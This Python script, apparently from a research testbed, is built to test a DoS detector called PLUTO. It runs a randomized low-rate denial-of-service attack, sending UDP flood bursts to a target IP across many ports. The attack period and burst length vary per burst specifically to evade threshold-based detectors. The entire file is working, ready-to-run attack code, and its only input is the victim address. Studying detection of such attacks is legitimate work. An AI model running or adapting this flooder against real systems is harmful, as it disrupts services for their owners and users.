#!/usr/bin/env python3
"""
PLUTO Randomized LDoS Attacker Script
=====================================
Generates stealthy, randomized Low-Rate DoS (LDoS) attack bursts where attack period (T)
and burst duration (L) dynamically vary per burst to evade traditional threshold detectors.
Designed to test PLUTO's Adaptive Autocorrelation & Harmonic Analysis (AUHT) Algorithm 1.

Usage:
    python random_traffic.py --target 10.0.0.1 --duration 60 --flows 72
"""

import argparse
import os
import random
import socket
import sys
import time

VICTIM_IP = "10.0.0.1"
PKT_SZ    = 1400


def main():
    parser = argparse.ArgumentParser(description="PLUTO Randomized LDoS Attacker Script")
    parser.add_argument("--target",   default=VICTIM_IP, help="Victim target IP (default: 10.0.0.1)")
    parser.add_argument("--t-min",    type=float, default=0.5, help="Minimum attack period T in seconds (default: 0.5s)")
    parser.add_argument("--t-max",    type=float, default=2.5, help="Maximum attack period T in seconds (default: 2.5s)")
    parser.add_argument("--l-min",    type=float, default=0.05, help="Minimum burst duration L in seconds (default: 0.05s)")
    parser.add_argument("--l-max",    type=float, default=0.50, help="Maximum burst duration L in seconds (default: 0.50s)")
    parser.add_argument("--flows",    type=int, default=72, help="Number of attacker UDP ports/flows (default: 72)")
    parser.add_argument("--duration", type=int, default=60, help="Total attack duration in seconds (default: 60s)")
    parser.add_argument("--log",      default="/tmp/attacker_random.log", help="Log file path (default: /tmp/attacker_random.log)")
    args = parser.parse_args()

    out_file = None
    if args.log:
        log_dir = os.path.dirname(args.log)
        if log_dir and not os.path.exists(log_dir):
            os.makedirs(log_dir, exist_ok=True)
        try:
            if os.path.exists(args.log):
                os.remove(args.log)
        except OSError:
            pass
        out_file = open(args.log, "w", buffering=1)

    def log_print(msg):
        print(msg)
        sys.stdout.flush()
        if out_file:
            out_file.write(msg + "\n")
            out_file.flush()

    ports = list(range(9000, 9000 + args.flows))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    log_print(f"[ATTACKER-RANDOM] Randomized LDoS Attack -> {args.target}")
    log_print(f"[ATTACKER-RANDOM] Parameters : T in [{args.t_min}, {args.t_max}]s | L in [{args.l_min}, {args.l_max}]s | Flows={args.flows}")
    log_print(f"[ATTACKER-RANDOM] Log File   : {args.log}\n")

    burst_n = 0
    start_time = time.time()

    try:
        while True:
            if args.duration > 0 and (time.time() - start_time) >= args.duration:
                log_print(f"[ATTACKER-RANDOM] Reached duration limit ({args.duration}s). Stopping attack.")
                break

            t_val = round(random.uniform(args.t_min, args.t_max), 2)
            l_val = round(random.uniform(args.l_min, args.l_max), 2)

            t0 = time.time()
            cnt = 0
            while (time.time() - t0) < l_val:
                try:
                    sock.sendto(b"\x00" * PKT_SZ, (args.target, random.choice(ports)))
                    cnt += 1
                except Exception:
                    pass

            burst_n += 1
            dur = time.time() - t0
            log_print(f"[ATTACKER-RANDOM] Burst #{burst_n:2d}: Sent {cnt:5d} UDP flood pkts in {dur:.3f}s (T={t_val}s, L={l_val}s)")

            gap = t_val - dur
            if gap > 0:
                time.sleep(gap)
    except KeyboardInterrupt:
        log_print("\n[ATTACKER-RANDOM] Interrupted by user.")
    finally:
        sock.close()
        log_print("[ATTACKER-RANDOM] Attack terminated.")
        if out_file:
            out_file.close()


if __name__ == "__main__":
    main()
